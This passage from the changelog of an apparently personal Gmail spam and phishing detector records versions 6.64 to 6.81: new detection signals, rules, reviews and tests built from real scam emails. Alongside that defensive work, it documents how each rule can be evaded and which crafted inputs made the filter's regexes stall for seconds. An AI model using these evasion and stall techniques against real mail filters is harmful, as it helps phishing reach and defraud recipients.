   empty, `signalsSkipped` is bumped, so the verdict is `_degraded` (retried once
   as `unevaluated:'error'`), and every signal that does not need the body still
   runs and can convict. For a message that stays clean-looking the end state is
   unchanged: flagged and stamped after one retry. `signalsSkipped` moved above
   it to be in scope.
2. **The post-deploy re-check only saw the newest 20 threads.** The search is
   newest-first, so more than 20 `SpamChecked` threads in the last two days
   silently dropped the oldest. The forced post-deploy cycle now asks for 100
   (about 100 reads, once per deploy); the routine timer keeps 20. Not 100: each
   MATCH costs a Drive write and three Gmail writes (~2-3 s), a bad pattern
   deploy matches broadly, and the run shares one 6-minute limit, so the loop
   also stops after a 120 s budget and says where. Threads it leaves are not
   deferred: the routine recheck re-reads only the newest 20, so they are not
   re-evaluated until another deploy forces a cycle. The log line says so. When a window fills, a
   `logInfo` line says older mail was not re-evaluated, so the gap is no longer
   invisible. The re-check still only HOLDS (v6.48.0); it never deletes.
3. **A throwing maintenance step skipped the re-check.** Only `destroySpam` has
   no outer try; `reviewGmailSpam` wraps its body in two blocks and
   `writeSpamFolderSnapshot` in one, but nothing enforced that, and
   `LAST_SEEN_VERSION` is recorded before the cycle, so an escaped throw cost a
   deploy's forced cycle its re-check and left it on the 30-minute timer. Each
   step now runs through `runMaintenanceStep()`, which logs the failure by name
   and increments `_maintenanceFailures`, which `processInbox()` adds to the
   run's error count. That counter is required: `logError()` increments nothing,
   so an isolated failure otherwise reported `errors=0` and Health status OK, and
   `prod_health.py` would have called a broken step healthy (a first draft of
   this change said it "still reaches the health row"; review showed that false).
   The heartbeat now reports ERRORS, where before an escaped throw reported
   THREW. `LAST_SEEN_VERSION` stays recorded early; with the steps isolated it
   now guards only a throw in `runPeriodicMaintenance()`'s own property calls, so
   it is belt-and-braces. A test still pins that a second run does not repeat the
   forced cycle. The steps still not isolated from each other's *effects* were
   checked in review: none depends on an earlier step having succeeded in a way
   that makes running it unsafe.

## v6.81.0

**Rule 11 now keys on the sponsored-ad template, not the sender's structure. v6.79.0 and v6.80.0 never fired on the mail they were built for.**

Signal 14 (v6.79.0) and Rule 11 (v6.80.0) required the From display name to
equal the dotted mailbox. That premise was never checked: the Gmail connector
returns only the bare sender address, the fixture's From line was written by
hand, and every test, mutation run and review inherited it. The real header,
pasted from Show original, is
`Trend Watchers Lab <cole.emerson.trendwatcherslab.com@email.cyberimpact.com>`,
so the signal did not fire; all five CI jobs and prod health were green while
the email stayed in the inbox and a manual run logged `processed=0 spam=0`.
Run against the real header, the old signal scored nothing. Nothing in the
sender structure separates this from a legitimate client on the same shared
relay, so no structural rule was rebuilt.

The tell that is in the message is its template: an "This is an advertisement."
disclaimer, the ad network's "If you no longer wish to receive promotional
messages from this advertiser" sentence, a "Sponsored Content" block, and a
"Sponsored by <name>" credit under each teaser. Signal 14 `sponsoredAdTemplate`
requires all four (the credit line at least twice) on the lower-cased,
whitespace-collapsed body, then on the tag-stripped HTML. The advertiser
sentence was added in review: six plausible editorial-newsletter bodies (a
Morning-Brew-style block, a Beehiiv sponsor block, a Taboola-style module)
carried the other three phrases and would have been deleted; none carries it.
The real message was confirmed HTML-only (`multipart/mixed`, one quoted-printable
`text/html` part), and its decoded body fires the signal. Review also found the
Python mirror did not collapse Unicode spaces (U+2009, U+3000, U+202F, U+FEFF,
U+2028) in the HTML path as JS does; fixed and pinned on both sides. The phrases live in `SPONSORED_AD_PHRASES`, which the
Python mirror loads from source. Measured against the user's whole mailbox, no
kept message contained the disclaimer, the block heading, or both. Still Rule
11, still DELETES at the user's explicit call, still behind the Drive-archive
gate; STRONG in `hasCorroboratingSignal()`. The fixture now carries the real
From header, and the end-to-end test reads that same `.eml`, so the outcome
(real message -> `analyzeMessage` -> Rule 11 -> `batchDelete`) is pinned.
Evasion is rewording any phrase, or an entity (`&nbsp;`) or zero-width character
inside one; entities are not decoded here. Mail already stamped `SpamChecked` is still
only HELD by the recheck path (v6.48.0), not deleted.

## v6.80.0

*Superseded by v6.81.0: this rule's signal required the From display name to equal the dotted mailbox, which the real email's header did not satisfy, so it never fired on the mail it was built for. Rule 11 now keys on the sponsored-ad template; see that entry.*

**Rule 11: a sender that signs as a brand domain on an ESP relay is now deleted from the inbox.**

v6.79.0 shipped Signal 14 as corroboration-only. That was the wrong deliverable:
the email it was built for ("The \"1973 Loophole\" in Trump's new financial
plan") stayed in the inbox, and a manual run logged `processed=0 spam=0`,
because a signal that no rule reads cannot convict. The review that approved it
checked whether the signal was safe and well-tested, not whether it removed the
reported email; the anti-spam expert had said it would not, and that was
reported as a caveat instead of the failure it was.

Rule 11 (`espRelayIdentity`) now convicts on its own and DELETES, at the user's
explicit call (the Rule 10 precedent). It is in `DESTRUCTIVE_RULES`, so the
Drive-archive gate applies: a message with no archive is quarantined, never
deleted, and every deletion leaves a copy in `Detected/`. Placed last in both
cascades, so any earlier rule still wins. Its false positive class is a
legitimate sender on a shared relay whose display name is exactly its
domain-shaped mailbox. Mail already stamped `SpamChecked` is still only HELD by
the recheck path (v6.48.0), not deleted. Review found `news.redcross.org.uk`
would read `org` as the brand label, so `uk` is out of the TLD allowlist.
Other plausible but unobserved false positives remain (a Google Group or bot
whose display name is its domain-shaped mailbox); the Drive archive is the
recovery path. The fixture moves from
`spam_folder_examples/` to `spam_examples/`; the test now drives the real From
header through `analyzeMessage()` and `disposeDetectedMessage()` to a
`batchDelete`, so the end-to-end outcome is pinned and not just the signal.

## v6.79.0

*Superseded by v6.81.0: Signal 14 as described here (display name == dotted mailbox) never fired on the real email, and it was corroboration-only, so it could not have removed it from the inbox either. See v6.80.0 and v6.81.0.*

**A sender that signs as a brand domain on an ESP relay now corroborates a Gmail spam verdict.**

"The \"1973 Loophole\" in Trump's new financial plan" reached the inbox from
`cole.emerson.trendwatcherslab.com@email.cyberimpact.com` and scored zero on
all fifteen signals: a gold-IRA lead-gen promo with a clean subject, a shared
ESP's sending domain and no bulk fingerprint. The first draft (add Cyberimpact
to `BULK_EMAIL_FINGERPRINTS`, blacklist the brand, add a "[Year] Loophole"
subject regex) was rejected in review. Bulk gates Rules 1-3, which delete, so
it would expose every legitimate sender on that ESP and convict nothing here;
the brand is in the local part, so a domain blacklist never matches; and the
subject regex matches NYT/WSJ/CPA tax coverage.

Signal 14 `espRelayIdentity` keys on the tooling instead: the mailbox is a
dotted brand domain (>= 3 labels, last a known TLD, the brand label absent
from the sending domain so own, sub- and sibling domains are spared) and the
From display name repeats it verbatim. A mill sending through
an ESP cannot sign as its own domain, so it writes the domain into the mailbox
and reuses the mailbox as the name. STRONG, corroboration only: it is in
`hasCorroboratingSignal()` and nowhere in `makeVerdict()` or
`getRuleFromSignals()`, so it never convicts from the inbox. Evasion is a
display-name rename; it buys time, not lasting coverage. A quarantine-only
inbox rule for this class (this signal + ad-disclaimer block + gold-IRA
vocabulary) was proposed and not built. Sweep now 15 booleans / 163,840
combinations; `EXPECTED_SIGNAL_COUNT` 16.

## v6.78.0

**Signal 13 counts cased astral letters the same way in JS and the Python mirror.**

The v6.77.0 review found that the letter loop walked UTF-16 units with
`charAt()` in JS, so a cased astral letter (Deseret, Osage, Adlam) was two
caseless surrogates there and one letter in Python. It could only flip a
borderline 40-letter or 70% result, but a mirror that disagrees with the
shipped code is exactly what Phase 7 exists to prevent. The loop is now
`for (const ch of body)`, which walks code points. The Python mirror also
measures the body in trimmed UTF-16 units, matching JS `body.length` after
`.trim()`, for the 1500-char gate. Pinned on both sides with Deseret
fixtures: letters counted, the 70% ratio, and the 750/751-character length
boundary. No signal, rule or constant changed.

## v6.77.0

**A Bcc'd ALL-CAPS free-mail note with an attachment now corroborates a Gmail spam verdict.**

v6.76.0 shipped (`sharpedgelab.com` blacklisted).

"CHARITY AND ORPHANAGE HOMES." from hindhouda2014@gmail.com, To someone else
(we were Bcc'd), with `DEAR BELOVED ONE [C=1].docx` and a 391-character
ALL-CAPS body ("PLEASE SEE READ AND VIEW THE ATTACHMENT FILE PROPOSAL ...
I AWAIT YOUR URGENT REPLY"), reached the Spam folder on 2026-10-20 and sat in
AWAITING_GRACE scoring zero on every signal: no link, no brand, no number, no
clickbait, and a real Gmail address.

New **Signal 13, `attachmentPayloadScam`**. All required: a free-mail sender;
an attachment; the recipient's own mailbox (Delivered-To, canonical form) is
in neither To nor Cc, and Delivered-To must exist; a plain body of at most
`LIMITS.attachmentNoteMaxChars` (1500) with no `http` or `www.`; at least 40
letters, 70%+ upper case. Linear scans, and length is checked first, so a
100 KB body costs nothing.

It is **corroboration only**, a STRONG point in `hasCorroboratingSignal()`.
Not in `makeVerdict()` or `getRuleFromSignals()`: a shouted note from a
person's own Gmail account is still a person, and Gmail's Spam verdict is
what licenses the delete. The exhaustive sweep (now 14 booleans, 81,920
combinations) pins that it convicts nothing in the inbox. The Python mirror and
Phase 7 parity cover it; fixture in `tests/spam_folder_examples/` (3).

Fault-injected: signal disabled in JS (parity + disposition red), dropped from
JS corroboration (disposition red), wired into `makeVerdict()` (cascades
disagree). Each went red; each file restored byte-identical.

## v6.76.0

**`sharpedgelab.com` is blacklisted.**

"Jim Rogers and Robert Kiyosaki just made the same call", From "D. Lewis from
SEL" <your@reports.sharpedgelab.com>, reached the Spam folder on 2026-10-20
and sat in AWAITING_GRACE: a gold-and-silver stock promo ("Robert is revealing
ONE stock ... 3X to 5X") sent through SES/Iterable. Only `bulk` fired; the
subject is a name-drop, not a clickbait pattern, and the domain was unknown.

The domain is a spam mill with no legitimate use, so it joins
`DEFAULT_DOMAINS.suspicious`: bulk + blacklist is Rule 1. No rule or signal
changed. `getBlacklist()` merges the list from source, so it is live on the
next trigger. Fixture added to `tests/spam_examples/` (58).

## v6.75.0

**A headline stuffed into the From name now corroborates a Gmail spam verdict.**

v6.74.0 confirmed working in prod (status OK, 6.74.0 live).

"Heart Doctor Says THIS “Healthy” Fruit Has as Much Sugar As a Candy Bar",
From "Stop Eating Fruit This Way - (Smart Fund Insiders)"
<daily@read.smartfundinsiders.com>, reached the Spam folder on 2026-10-11 and
sat in AWAITING_GRACE. It is the campaign caught on 2026-09-18 from
bondlyst.com and on 2026-05-04 from frontiercapitalreport.com — both times
only by the blacklist. On a fresh domain it scored FEAR and nothing else: one
weak point, two needed. Signal 1c flags a From name over 50 characters; this
one is exactly 50.

New **Signal 12, `headlineFromName`**: the display name is "<headline> <sep>
<brand>" — a space-delimited `-`, `|`, en dash or em dash, at least two words
before it and something after it. 633 of the 704 detections in the Raw Log
(90%) have that shape.

It is **corroboration only**. Two of the 26 ham fixtures have the same shape
(a Toast receipt, "The LINE Austin - P6 Up 'n go Pay"), so no inbox rule reads
it — makeVerdict() and getRuleFromSignals() are unchanged, and the exhaustive
sweep (now 13 booleans, 40,960 combinations) pins that. In
hasCorroboratingSignal() it shares the From name's single weak point with
suspiciousFromName, so a name tripping both still scores one. Measured on the
corpus: ham corroborating 1/26 before and after (neither receipt has a second
weak signal); spam and scam 65/65 before and after.

Fault-injected: signal disabled in JS (26 parity failures + 4 disposition
failures), dropped from JS corroboration, double-counted with 1c, dropped from
the Python mirror (the new fixture fails), and wired into an inbox rule (the
cascades disagree). Each went red; each file restored byte-identical.

Security review: the From name can still supply both weak points on its own
(clickbait and fear scan subject + From), so "Heart Attack Warning - Health
Daily" with an empty subject corroborates from the display name alone.
Accepted and documented in hasCorroboratingSignal(): the cost is a misfiled
message losing its grace window. Known, accepted mirror divergence: U+0085,
U+001C and U+FEFF split or trim differently in JS and Python; Phase 7 parity
flags it if a fixture ever contains them.

New fixture `tests/spam_folder_examples/Heart Doctor Says THIS Healthy Fruit
Has as Much Sugar As a Candy Bar.eml`.

## v6.74.0

**One crafted email can no longer stall a run for seconds.**

v6.73.0 confirmed working in prod: the "Storage 100% Full" phish was deleted
from Spam at 01:58 UTC on 2026-10-07, on the first run after the deploy.

The v6.73.0 security review measured `extractEmailAddress()` at 12.9 s on a
100 KB From header. That function runs on every message, on all five paths,
before the whitelist check. Five regexes over sender-controlled text retried
from every start position, which is quadratic. Measured on 100 KB inputs
before the fix:
- `extractEmailAddress()` comment-form lookup `/([^\s<>()]+@[^\s<>()]+)/`:
  8.0 s on 100 KB of letters.
- Its angle-bracket lookup `/<([^>]+)>/`: 4.4 s on 100 KB of `<`.
- The display-name strips in `Intelligence.gs` (`/<[^>]*>$/`) and
  `SpamFolder.gs` (`/<[^>]*>/g`): 4.4 s each.
- `stripHtmlTags()` (`/<[^>]+>/g`): 4.4 s on an HTML body of 100 KB of `<`.
  Its comment called it "O(n) and safe against ReDoS". It was wrong: having
  no nested quantifiers does not stop a regex from retrying at every `<`.

All five are now linear scans: `firstAngleContent()`, `stripTrailingAngle()`,
`stripAngles()` and `replaceAngles()` in `LinkGraph.gs`. The worst
adversarial input now takes 2 ms. Output is unchanged. Each scan was fuzzed
against the regex it replaced on 1.2 million inputs with zero mismatches.
`test_link_graph.js` keeps a seeded 50,000-input version of that comparison,
plus 250 ms bounds on the hostile inputs. Both were fault-injected: putting
the old regex back fails the bound, and a one-character change to a scanner
fails the comparison. `Signals.gs` Signal 1c uses the same helper (it was
bounded by the 500-character From cap, now consistent).

## v6.73.0

**A cloud-storage phish in Spam is deleted now instead of after 7 days.**

"🔔 Action Required: Storage 100% Full" (2026-10-06): a fake "payment failed
for your Cloud storage renewal" page on `storage.googleapis.com`, sent as
`geoff.c.freedman <alert-4419@plisc.ivz>` with a forged `To: me@aol.com`.
Gmail filed it in Spam, but the detector found one weak point (subject fear),
so it was not corroborated and waited out the grace period. Two structural
tells, both campaign tooling, each +1 inside an existing signal:
- **Signal 2f** also scores a random-case `Content-Transfer-Encoding` token in
  any MIME part (`AYKgrrCx0z`), judged by `hasRandomCaseLabel()`. Broken but
  innocent tokens (`utf-8`, `7-bit`) do not score.
- **Signal 2g** also scores a From display name that is the recipient's own
  local part (`geoff.c.freedman`). The match is against Delivered-To only,
  which also survives this phish's forged To. Review caught the first draft
  matching every To address, so `jsmith <jsmith1987@yahoo.com>` writing to
  `jsmith@work.com` would have scored. `@domain` and `+tag` are cut from the
  name first. The whole name must match, dots removed. A name with a space
  never matches, since a real name is Signal 10's job. The user's own
  mailboxes are excluded. No message in the mailbox outside Spam carries this
  display name from another address.

Neither convicts in the inbox (non-bulk mail still needs 3 points). New
`tests/spam_folder_examples/` holds Gmail-flagged mail that must corroborate,
not convict. It is part of Phase 7 parity, which was fault-injected and went
red on this fixture.

## v6.72.0

**Deploys show progress and an ETA. Signal 11 matching is tightened.**

v6.71.0 confirmed working in prod: the "New Voice Message Notification" phish
was deleted from Spam at 02:58 UTC on 2026-10-05 under Rule 10
(`CALENDAR_LURE`).

Deploy progress, at the user's request: a 5-15 minute pipeline that prints
nothing reads as hung.
- **Each job prints one progress line** to its log and the run's summary page,
  e.g. `[███░░] 3/5 · validate ✓`.
- **`verify-prod` prints a line on every poll**, e.g. `[████░] 4/5 · validate ✓
  · verify-prod waiting for 10-min trigger (attempt 2/20) · ~6m left`. The ETA
  comes from the health marker's last-run time, not the loop counter, because
  the wait is the 10-minute trigger.
- **`prod_health.py`** prints `Next run due ~HH:MM UTC (in Nm)`.
- **New `scripts/watch_deploy.py`** follows a run from a terminal in the same
  format. Job ETAs are medians of recent successful runs; `verify-prod` uses
  the trigger clock.
- The `verify-prod` loop now captures output with `if out=$(...)`, so `bash -e`
  does not exit on the first unhealthy attempt. Simulated offline with a fake
  `prod_health.py`: unhealthy with an ETA, then no marker, then healthy.
- The stale comment saying the marker updates "~1 min" after a deploy is fixed
  (it is every 10 minutes).

Signal 11 nits:
- **The title match now spans newlines** in JS (`[\s\S]*`), matching
  Python's `re.S`. This was a confirmed parity gap.
- **The `text/calendar` test is line-anchored**, so it means a MIME part
  header, not the words anywhere in a body.
- Two new tests, each verified to fail when its fix is reverted.
- Constants moved, one duplicated comment removed, and one key comment
  corrected.

---

## v6.71.0

**New Signal 11 / Rule 10: voicemail lures in unknown-sender calendar invites.
Rule 10 deletes.**

The 2026-09-30 "New Voice Message Notification Received" was a real Google
Calendar invite from a compromised Workspace account
(`ken.roberts@lakeviewmillworks.com`, valid SPF/DKIM). "Listen to voicemail"
was wrapped by Calendar in `google.com/url` and pointed at the typosquat
`strykertraiilers.com`. Gmail spam-filed it, but we scored it zero, so it sat
waiting for the 7-day grace period. I initially recommended against building a
rule. The user overruled that, correctly: it is phishing, and they want it
deleted.

All four conditions are required:
1. A real invite: a `text/calendar` MIME part.
2. Google's own "Invitation from an unknown sender:" subject marker, meaning
   the user has never interacted with this organiser.
3. A message-waiting pretext **in the event title** (`CALENDAR_LURE_PATTERNS`:
   voice-mail, voice/audio message, note, memo or recording, fax message or
   document).
4. A payload: an anchor whose destination, after `unwrapGoogleRedirect()`
   (the first `q=` wins), is neither the sender's domain nor a
   `CALENDAR_SAFE_LINK_DOMAINS` host. That list covers Calendar's own Google
   hosts (`calendar.`, `meet.`, `support.`, `www.`), `tel.meet`, Zoom, Teams,
   Webex, GoToMeeting and Calendly. Docs, Sites and Drive are deliberately not
   on it.

Rule 10 is in `DESTRUCTIVE_RULES` at the user's explicit request; like every
delete, it archives to Drive first. Signal 11 is also a STRONG corroborator, so
the phish still in Spam is deleted on the first run after deploy.

An independent review of the draft found it would **delete ordinary
invites**, and both flaws were fixed before shipping:
- **Phone numbers counted as a payload.** Every Meet and Zoom invite carries
  dial-in numbers.
- **The lure matched anywhere in the description.** A recruiter writing "if I
  miss you I'll leave a voicemail" would have qualified.

Also from the review: Meet's `tel.meet` and Calendly links were confirmed in
the user's real invites and are now safe-listed. `google.com` is no longer
wholly safe. The lure wording now covers hyphenated and "audio message"
forms.

Tests:
- 23 JS assertions: the delete path, and each guard (no calendar part, known
  organiser, the lure only in the description, a phone number, Zoom, Meet,
  `tel.meet`, Calendly, Teams personal meetings, the sender's own domain, a
  payload on Google Sites, a doubled `q=`, a malformed redirect). Each guard
  fails when removed.
- New fixtures: the real phish, and a legitimate unknown-sender invite titled
  "Voicemail system setup walkthrough". It carries the real Meet invite's link
  set (including `tel.meet`, Calendly and a dial-in block), and the draft
  would have deleted it.
- The exhaustive cascade sweep is now 20,480 combinations.
- Two of the user's real unknown-sender invites (Biorender, PBC AGM) score
  zero in both implementations.

---

## v6.70.0

**Every Google Calendar invite scored a spam point. It no longer does.**

Signal 2g ("recipient address used as a name", v6.66.0) adds one weak point
when the subject contains the recipient's own local part. The target is
`geoff.c.freedman, Claim Your Free Medicare Kit`. But Google Calendar appends
the attendee's full address to every invite subject: `Invitation: Board Onsite
@ Sat Oct 19, 2024 9am - 12:30pm (PDT) (geoff.c.freedman@gmail.com)`. So all
~200 invites in the user's mailbox scored one point.

- **Inbox:** harmless, because non-bulk mail needs 3+ points.
- **Spam folder:** a legitimate invite that Gmail misfiled was one weak hit
  away from the two weak points that skip the 7-day grace period and delete
  it immediately.

Found while diagnosing the "New Voice Message" calendar-invite phish in Spam,
whose only point was this one.

The fix removes the full address from the subject before looking for the local
part, because an address is not a name used as a greeting. A subject carrying
both still scores. JS tests pin all three cases, and a new calendar-invite ham
fixture makes Phase 7 parity fail if either implementation reverts (both
fault-injected).

No independent review this time: the change only narrows a weak signal. The
only detection given up is a spammer using the full address as the greeting
instead of the local part.

---

## v6.69.0

**Close the four callback-scam gaps v6.68.0 named.**

v6.68.0 caught the "Google Workspace" scam (confirmed in prod: deleted from Spam
at 02:08 UTC on 2026-10-05 as `CALLBACK_PHISHING,SELF_NAMED_SENDER`) and listed
four ways the same campaign could still slip past. All four are closed here.
Every new path is limited to Rule 9's quarantine, except the regional free-mail
domains, which are equivalent to Gmail.

- **Bcc, undisclosed recipients, bare To, dropped middle initial.** Signal 10
  needed a To display name identical to the From name. New `selfNamedLoose`
  instead requires every 2+ character From-name word to appear among the To
  name or the words of the To / Delivered-To local parts (`geoff.c.freedman@`).
  It is looser, so it fills **only** Signal 9's brand slot. A Signal 9 hit
  that rests on it alone is marked `_callbackLooseOnly`, and
  `hasCorroboratingSignal()` refuses to count it. The result is an inbox
  quarantine; it never triggers Spam-folder deletion. Local-part words come
  only from the recipient's own mailbox (Delivered-To, plus the To entry that
  is that mailbox). All the not-yourself guards still apply.
- **Encoded names.** The names are now read from the decoded `getFrom()` /
  `getTo()` instead of the raw headers. Previously an RFC 2047 encoded-word
  name had no spaces and failed closed, so one line of tooling evaded the
  check. The Python mirror decodes To the same way (`_decoded_to`), and the
  parity bridge stubs `getTo()` from it.
- **Disguised phone numbers.** `deobfuscatePhoneText()` applies NFKC
  (full-width digits), turns an `o` touching a digit into `0` (`1-8OO-…`) and
  joins single spaced digits. `TOLL_FREE_DIGIT_RUN` accepts the joined run only
  when it has a toll-free prefix, since the separator requirement was the
  guard against order numbers. Only Signal 9's phone check reads it.
- **Sender domains.** Added hotmail.ca/.fr, live.ca/.co.uk, outlook.fr,
  yahoo.ca/.fr/.co.in, rocketmail.com, gmx.de, web.de and mail.ru to
  `FREE_MAIL_DOMAINS`. These also feed Signal 8, under the same criteria as
  Gmail. qq.com and 163.com are deliberately excluded because their addresses
  are numeric by design, which Signal 8 would read as machine-generated.
  `onmicrosoft.com` goes in a new `THROWAWAY_TENANT_DOMAINS` that only Signals
  9 and 10 read, since machine-looking tenant names are normal there.

An independent review of the draft found three must-fixes, all fixed and
pinned by tests that fail on the old code:
- **Quadratic loop.** The first `o`-to-`0` loop took one pass per `o`, so a
  gmail.com sender could submit `1` followed by 64K `o`s. It measured 10.5 s
  in the test suite and would take minutes in Apps Script, stalling every
  run. It is now a single linear pass (3 ms).
- **Uncapped To with quadratic regexes.** Reading To from `getTo()` dropped the
  200-character cap, and the address regexes backtracked quadratically on it:
  20.7 s on 100 KB. Addresses are now found by splitting on one character
  class (2 ms). The header is deliberately not truncated, because cutting it
  could drop the user's own address from the not-yourself guard.
- **The loose match reached deletion.** `callbackPhishing` is itself a STRONG
  corroborator, so the draft's claim that the loose match was quarantine-only
  was false. Fixed with `_callbackLooseOnly`, as above.
Also from the review: the toll-free run now treats letters and `#` as part of
the surrounding token, so `order #8775551234` and an id inside a URL are not
phone numbers. And the Python `CALLBACK_PHONE_PATTERN` uses `re.ASCII` to match
JS `\d`. (Superseded after release, with no version bump: the `.gs` pattern now
uses `[0-9]` and Python loads it from source, so there is no hand copy left.)

Each path has a test that was verified to fail when the path is removed
(fault-injected). One new scam fixture combines a bare To, a dropped middle
initial, an encoded From name, `outlook.fr` and `1-8OO-4O2-7731`, so the Python
mirror is compared against the JS on it. The user's real 2021 self-forward from
a second Gmail account still does not fire.

---

## v6.68.0

**The callback-scam campaign swapped brands and scored zero. Detect the
self-spoof instead of chasing the brand list.**

The 2026-09-30 miss, "Thank You for Your purchase #54123650": a fake $293
"Google Workspace" invoice from `allbashashaik170@gmail.com`, two support phone
numbers, no links. Gmail filed it as spam; we scored it zero on all eleven
signals, so it sat in the 7-day grace period instead of being deleted. It is the
same campaign as the 2026-09-17 Norton scam. Signal 9 needs free mail + an
impersonated brand + billing language + a phone number, and three of the four
held. `IMPERSONATED_SUPPORT_BRANDS` did not name Google Workspace.

Two changes:

- **Brand list.** Added `google workspace`, `microsoft 365`, `office 365`,
  `bitdefender`, `kaspersky`, `webroot`, `totalav`, `trend micro`. The phishing
  review dropped `google one` (it matches "Google one-time code") and kept
  venmo/zelle/ebay out, because real person-to-person invoices name them.
- **Signal 10, `selfNamedSender`.** Both scams set the From display name to the
  recipient's own name (`Geoff C Freedman <allbashashaik170@gmail.com>` to
  `Geoff C Freedman <geoff.c.freedman@gmail.com>`). That comes from the
  campaign's template and does not rotate with the brand. It fires when the sender is free mail and the From and To
  display names match as word sets (case, order, quotes, dots, commas and
  zero-width characters ignored, at least two words of 2+ characters). Three
  more conditions must hold. The sender must not be one of the recipient's
  mailboxes in To, Cc or Delivered-To, compared in Gmail's canonical form
  (dots, `+tag`, googlemail). And no 3+ letter word of the name may appear in
  the sender's local part, which excludes `geoff@icloud.com`.
  It convicts nothing in the inbox alone. It is a STRONG Spam-folder
  corroborator, and it fills Signal 9's brand slot (Rule 9 still quarantines).

Two independent reviews (phishing, security) were run before shipping. Both
found the same must-fix in the first draft: it compared addresses as raw text,
so mail to yourself at a `+receipts`, dotless or googlemail address fired.
Fixed, with tests that each fail when their guard is removed (fault-injected).
New fixtures: the missed scam (`scam_examples/`), and two near-miss hams (a
receipt forwarded to your own alias, one from your own iCloud account) so the
Python mirror's guards are compared against the JS on real files.

Checked against the user's own mail: their other accounts (work domains) are
not free mail, and a real 2021 self-forward from a second Gmail account does
not fire (bare To, different name spelling).

Known gaps, not addressed here: a To with no display name (Bcc,
undisclosed-recipients) never fires; RFC 2047-encoded names fail closed; the
phone pattern misses obfuscated digits; `FREE_MAIL_DOMAINS` lacks several
regional domains and `onmicrosoft.com`.

---

## v6.67.0

**One weak signal no longer skips the Spam-folder grace period.**

`hasCorroboratingSignal()` gates immediate permanent deletion of mail Gmail
already put in Spam. Until now any one signal was enough — including a single
clickbait, fear, marketing-format or From-name hit. Those are vocabulary, and
vocabulary is what Gmail's own false positives share with spam: a misfiled
newsletter matching one pattern was deleted the same run instead of sitting in
Spam for the 7 days in which the user can click "Not spam". Both independent
reviews of v6.66.0 flagged it.

Now: any STRONG signal still corroborates alone (blacklisted sender, service
impersonation, brand-mismatched CTA, machine-generated free-mail address,
callback phishing, empty subject + attachment); weak signals need two points
between them, with `clickbaitCount` counting per pattern.

Measured on the Raw Log before changing it: of the 3 `GMAIL_SPAM_CORROBORATED`
deletions ever, `raju47326yu@gmail.com` (strong) is unchanged, and two
"Storage 100% Full" scams (FEAR only) would have waited out the grace period
and been deleted then. Nothing that was kept would now be deleted.

Also closes a gap the new invariant found: `emptySubjectWithAttachment` was
never in the corroboration list, so Rule 5 — which deletes on its own in the
inbox — was the one conviction the Spam folder did not honour.

Two exhaustive checks over all 5,120 signal combinations pin it: every inbox
conviction corroborates, and corroboration equals "a strong signal or 2+ weak
points" stated independently. Restoring the old one-signal rule, or dropping
Rule 5 from the strong list, each turns them red.

---

## v6.66.0

**A MyChart reward-survey scam and a stock-promo mailer scored zero on every signal.**

Three messages sat in Gmail's Spam folder awaiting the 7-day grace period
because no signal corroborated Gmail. They were read from a manual download
(v6.65.0's Drive copies landed minutes later) and are now fixtures.

- Two MyChart "Free Medicare Kit" survey scams from throwaway `.us` domains.
  Non-bulk, so only Rule 4 (3+ clickbait) can act. Three new signals, each +1,
  each on a feature the campaign cannot rotate cheaply:
  - **2e, survey-scam disclaimer** (`BODY_SURVEY_SCAM_PATTERNS`): the footer
    disclaims the brand it impersonates — "not affiliated with MyChart ...
    makes no claim". A real brand never disclaims itself.
  - **2f, forged sender headers**: a Date header that is not a date
    (`_smtpDate . 646048175` — an unfilled template variable), or a sender
    domain with random capitalisation (`ktKCtzuMO.us`). Checked against all 84
    fixtures: only the two scams trip it. The case check first flagged
    `F.FinanceInsiderPro.com`, so it requires every lowercase run to be <= 3
    letters — CamelCase is made of words; random case is not.
  - **2g, recipient address as name**: the subject contains the recipient's
    own local part from `To:` ("geoff.c.freedman, ..."). Also newly fires on
    the existing OpenClaw fixture.
- "What really happened in Beijing?": `globalaxisintel.com` blacklisted (Rule 1).

**What review removed.** A phishing-specialist and a security review of the
first draft killed four subject patterns before release. `what really
happened` and `claim your free` matched NYT, Platformer, Starbucks, Epic and
Audible mail and added no detection. A generic "dotted-token, comma" greeting
matched "Node.js, Deno and Bun" and "3.5, the new release" — hence 2g matches
the recipient's own address instead. A `Brand-Rewards` display-name pattern
matched "Black Friday Mega-Deals". This matters most in the Spam folder, where
one signal means immediate deletion rather than a 7-day grace period.

Each new signal was disabled in turn and its fixtures went red; a JS-only
change to 2g failed Phase 7 parity on 5 fixtures. No ham fixture fires any of
the three.

**v6.65.0 follow-ups from review** (no blocker found; majors addressed):

- `sweepSpamFolderCopies()` trashes Spam-folder copies older than
  `gmailSpamGraceDays + 7` days — `AWAITING_GRACE` is where Gmail's own false
  positives land, so v6.65.0 put some legitimate mail in Drive with no expiry.
  It trashes only `<16-hex>.eml` names, visits every folder of that name,
  skips trashed folders, and survives a per-file failure.
- No copy is written if the `Spam Folder` subfolder is link-shared or has any
  editor or viewer: files inherit sharing.
- The subfolder is resolved once per `reviewGmailSpam()` call, not per message.
- Correction: v6.65.0's version change was not a general backfill — the forced
  re-review is capped at `REVIEW_LIMIT` (20). The folder held 10, so it was.

Trashed rather than permanently deleted: permanent deletion needs the Drive
advanced service, which would change `appsscript.json` (the deploy path).

---

## v6.65.0

**Spam the detector could not corroborate is now copied to Drive, so it can be read.**

A MyChart "Free Medicare Kit" scam from a random-string `.us` domain sat in the
Spam folder scoring zero on every signal — a known detection gap that could not
be diagnosed. The Gmail connector refuses SPAM outright, even fetching by thread
id ("The caller does not have permission"), and no local token has a Gmail
scope. The Spam Folder tab carried sender and subject, not the message; the only
route to the body and headers was the user downloading it by hand.

`reviewGmailSpam()` Phase 1 now writes every `AWAITING_GRACE` message to
`<SPAM_LOG_FOLDER_ID>/Spam Folder/<messageId>.eml` via `archiveSpamFolderCopy()`.
The filename is the tab's `MessageId` column, so a row maps to its file with no
lookup. Whitelisted mail is not copied (legitimate mail has no business in
Drive); corroborated mail is already archived under `Detected/` before deletion.

Existence is checked before `getRawContent()`, so the forced full re-review on a
version change costs one Drive query per already-copied message rather than a
second raw read and a duplicate file. The copy never throws and has no bearing on
any delete decision. Four injected faults (no existence check, whitelisted
copied, wrong name, never called) and a fifth (rethrow — caught only by a tally
assertion, because the per-thread catch otherwise masks it) each turn a
`test_disposition.js` check red.

This release's version change is itself the backfill: it forces a full
re-review, which copies the mail already sitting in the folder.

---

## v6.64.0

**The parity net could pass while asserting nothing.**

`tests/parity_signals.js` derived its signal key list from a live probe call
with `|| {}` on the end. `collectSignals()` returns `null` for a whitelisted
sender, so a probe address that ever became whitelisted yielded
